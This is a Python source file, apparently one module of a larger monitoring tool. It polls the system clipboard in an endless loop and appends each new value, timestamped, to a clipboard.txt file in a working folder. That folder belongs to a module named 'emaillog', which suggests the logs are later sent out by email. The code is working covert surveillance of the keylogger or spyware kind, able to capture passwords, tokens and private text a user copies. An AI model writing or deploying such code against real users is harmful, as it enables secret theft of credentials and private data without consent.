import pyperclip, time, emaillog
from helpers import get_time

# Parameters
from param import CLIPBOARD_LOOP_TIME

# Checks if the clipboard has changed every CLIPBOARD_LOOP_TIME seconds
# If clipboard has changed, logs the clipboard contents
def log_clipboard_loop():
    recent_value = ""
    while True:
        time.sleep(CLIPBOARD_LOOP_TIME)
        current_value = pyperclip.paste()
        if current_value != recent_value:
            with open(f'{emaillog.working_folder}/clipboard.txt', 'a', encoding='utf-8') as file:
                recent_value = current_value
                file.write(f'{get_time()}\n')
                file.write(f'{recent_value}')
                file.write(f'\n--------------------------------------------------------------------------------\n')
                